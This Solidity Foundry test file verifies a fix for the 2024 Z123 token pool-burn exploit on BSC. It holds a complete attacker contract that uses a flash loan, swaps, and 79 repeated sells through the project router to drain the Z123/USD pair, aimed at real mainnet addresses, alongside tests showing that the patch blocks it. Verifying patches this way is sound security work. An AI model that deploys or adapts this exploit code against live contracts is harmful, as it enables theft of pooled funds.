// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Z123 (SesameCloudToken, BSC, Apr 2024) pool-burn exploit.
//
// The fix (patch/fix.diff): SesameCloudToken.update(pair, amount) now requires
// pair == _msgSender(), so a minter can only burn its own Z123 and can no longer move
// Z123 out of the Z123/USD pair. The patched runtime in patch/runtime/<address>.hex is
// the patched source (patch/src/SesameCloudToken.sol) compiled with the on-chain
// contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-04-Z123_exp --match-path test/Z123_patch.sol -vv

interface IZ123Token {
    function balanceOf(address account) external view returns (uint256);
    function approve(address spender, uint256 value) external returns (bool);
    function transfer(address to, uint256 value) external returns (bool);
    function isMinter(address account) external view returns (bool);
    function update(address pair, uint256 amount) external;
}

interface IZ123Router {
    // The QiaoswapV2 router and the project router return nothing from this function.
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IZ123V3Pool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IZ123Pair {
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
}

IZ123Token constant Z123 = IZ123Token(0xb000f121A173D7Dd638bb080fEe669a2F3Af9760);
IZ123Token constant USD = IZ123Token(0x55d398326f99059fF775485246999027B3197955);
IZ123V3Pool constant FLASH_POOL = IZ123V3Pool(0x36696169C63e42cd08ce11f5deeBbCeBae652050);
IZ123Router constant ROUTER = IZ123Router(0x901c0967DF19fA0Af98Fd958E70F30301d7580dD);
IZ123Router constant PROJECT_ROUTER = IZ123Router(0x6125c643a2D4A927ACd63C1185c6be902eFd5dC8);
address constant PAIR = 0x93515A5Dbc2834D687721111d966DE472d682a47;
address constant DEAD = 0x000000000000000000000000000000000000dEaD;

/// The DeFiHackLabs attack from test/Z123_exp.sol (it runs inline in the test contract
/// there), moved into its own contract so it can run against both versions.
contract Z123Attacker {
    function run() external {
        USD.approve(address(ROUTER), type(uint256).max);
        Z123.approve(address(ROUTER), type(uint256).max);
        USD.approve(address(PROJECT_ROUTER), type(uint256).max);
        Z123.approve(address(PROJECT_ROUTER), type(uint256).max);
        FLASH_POOL.flash(address(this), 18_000_000 ether, 0, "");
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        address[] memory path = new address[](2);
        path[0] = address(USD);
        path[1] = address(Z123);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            18_000_000 ether, 1, path, address(this), block.timestamp
        );

        path[0] = address(Z123);
        path[1] = address(USD);
        for (int256 i = 0; i < 79; i++) {
            PROJECT_ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
                7125 ether, 1, path, address(this), block.timestamp
            );
        }

        USD.transfer(address(FLASH_POOL), 18_000_000 ether + fee0);
    }
}

contract Z123PatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xb000f121a173d7dd638bb080fee669a2f3af9760.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 38_077_210);
        vm.label(address(Z123), "Z123");
        vm.label(address(USD), "BSC-USD");
        vm.label(PAIR, "Z123/USD pair");
        vm.label(address(PROJECT_ROUTER), "ProjectRouter");
    }

    function _applyPatch() internal {
        vm.etch(address(Z123), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _reserves() internal view returns (uint256 usd, uint256 z123) {
        (uint112 r0, uint112 r1,) = IZ123Pair(PAIR).getReserves(); // token0 = USD, token1 = Z123
        return (r0, r1);
    }

    /// Control: on the original token the same attack drains the pair's USD.
    function test_vulnerable_exploitDrainsPair() public {
        (uint256 usdBefore, uint256 zBefore) = _reserves();
        Z123Attacker attacker = new Z123Attacker();
        attacker.run();
        (uint256 usdAfter, uint256 zAfter) = _reserves();
        uint256 profit = USD.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker profit (USD)", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair USD reserve before", usdBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair USD reserve after", usdAfter, 18);
        emit log_named_decimal_uint("vulnerable: pair Z123 reserve before", zBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair Z123 reserve after", zAfter, 18);
        assertGt(profit, 135_000 ether, "vulnerable token: attacker profits");
        assertLt(usdAfter, usdBefore - 135_000 ether, "vulnerable token: pair loses USD");
    }

    /// The patched token: the same attack reverts at the first update(pair, ...) and the pair keeps its funds.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 usdBefore, uint256 zBefore) = _reserves();
        uint256 pairUsdBefore = USD.balanceOf(PAIR);
        uint256 pairZBefore = Z123.balanceOf(PAIR);
        uint256 deadBefore = Z123.balanceOf(DEAD);

        Z123Attacker attacker = new Z123Attacker();
        vm.expectRevert(bytes("update: can only burn the caller's own tokens"));
        attacker.run();

        (uint256 usdAfter, uint256 zAfter) = _reserves();
        emit log_named_decimal_uint("patched: attacker USD", USD.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pair USD reserve", usdAfter, 18);
        emit log_named_decimal_uint("patched: pair Z123 reserve", zAfter, 18);
        assertEq(USD.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(usdAfter, usdBefore, "pair USD reserve unchanged");
        assertEq(zAfter, zBefore, "pair Z123 reserve unchanged");
        assertEq(USD.balanceOf(PAIR), pairUsdBefore, "pair USD balance unchanged");
        assertEq(Z123.balanceOf(PAIR), pairZBefore, "pair Z123 balance unchanged");
        assertEq(Z123.balanceOf(DEAD), deadBefore, "no Z123 burned out of the pair");
    }

    /// The minter (the project router) can no longer burn the pair's Z123, but can still burn its own.
    function test_patched_minterBurnsOnlyOwnTokens() public {
        _applyPatch();
        address minter = address(PROJECT_ROUTER);
        assertTrue(Z123.isMinter(minter), "project router holds the minter role");

        uint256 pairZBefore = Z123.balanceOf(PAIR);
        vm.prank(minter);
        vm.expectRevert(bytes("update: can only burn the caller's own tokens"));
        Z123.update(PAIR, 2850 ether);
        assertEq(Z123.balanceOf(PAIR), pairZBefore, "pair balance untouched");

        deal(address(Z123), minter, 1000 ether);
        uint256 deadBefore = Z123.balanceOf(DEAD);
        vm.prank(minter);
        Z123.update(minter, 400 ether);
        assertEq(Z123.balanceOf(minter), 600 ether, "minter burned 400 of its own Z123");
        assertEq(Z123.balanceOf(DEAD), deadBefore + 400 ether, "burned to the dead address");
    }

    /// Honest trading through the normal router is unaffected: buy and sell back at the AMM price.
    function test_patched_normalRouterTradingWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(USD), alice, 1000 ether);

        vm.startPrank(alice);
        USD.approve(address(ROUTER), type(uint256).max);
        Z123.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(USD);
        path[1] = address(Z123);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(1000 ether, 1, path, alice, block.timestamp);
        uint256 bought = Z123.balanceOf(alice);
        emit log_named_decimal_uint("patched: alice bought Z123", bought, 18);
        assertGt(bought, 3000 ether, "~0.28 USD per Z123 before fees");

        path[0] = address(Z123);
        path[1] = address(USD);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(bought, 1, path, alice, block.timestamp);
        vm.stopPrank();

        uint256 back = USD.balanceOf(alice);
        emit log_named_decimal_uint("patched: alice USD after round trip", back, 18);
        assertEq(Z123.balanceOf(alice), 0);
        assertGt(back, 800 ether, "round trip only costs the token's transfer fees and the swap fee");
        assertLt(back, 1000 ether, "no free profit");
    }
}
